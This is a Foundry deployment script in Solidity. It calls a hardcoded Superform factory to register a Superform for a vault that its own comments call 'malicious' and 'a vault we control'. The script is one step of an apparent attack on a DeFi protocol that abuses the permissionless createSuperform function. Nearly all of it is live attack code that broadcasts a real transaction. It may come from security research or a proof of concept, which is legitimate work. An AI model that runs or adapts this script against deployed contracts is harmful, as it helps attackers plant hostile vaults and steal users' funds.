// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";
import {DataLib} from "../superform_repo/src/libraries/DataLib.sol";

/**
 * @title CreateSuperformForVault
 * @notice Creates a Superform for a vault we control
 */
contract CreateSuperformForVault is Script {
    address constant SUPERFORM_FACTORY = 0xD85ec15A9F814D6173bF1a89273bFB3964aAdaEC;
    address constant MALICIOUS_VAULT = 0x3491966dfa58C710ceB4E1ED1e89d28337F545c7;
    address constant AUTHORIZED = 0xC417496D46eD390514cEABE2297ec6d65Df214a4;
    
    function run() external {
        vm.startBroadcast();
        
        console.log("Creating Superform for malicious vault...");
        console.log("Vault:", MALICIOUS_VAULT);
        console.log("Form Implementation ID: 0 (ERC4626Form)");
        
        // Create superform with formImplementationId = 0 (ERC4626Form)
        // This is permissionless
        (bool success, bytes memory returnData) = SUPERFORM_FACTORY.call(
            abi.encodeWithSignature("createSuperform(uint32,address)", uint32(0), MALICIOUS_VAULT)
        );
        
        if (success && returnData.length >= 64) {
            (uint256 superformId, address superform) = abi.decode(returnData, (uint256, address));
            console.log("Superform created!");
            console.log("SuperformId:", superformId);
            console.log("Superform address:", superform);
            
            // Verify it exists
            (bool exists, ) = SUPERFORM_FACTORY.call(
                abi.encodeWithSignature("isSuperform(uint256)", superformId)
            );
            console.log("Verified in factory:", exists);
        } else {
            console.log("Failed to create superform:");
            console.logBytes(returnData);
        }
        
        vm.stopBroadcast();
    }
}






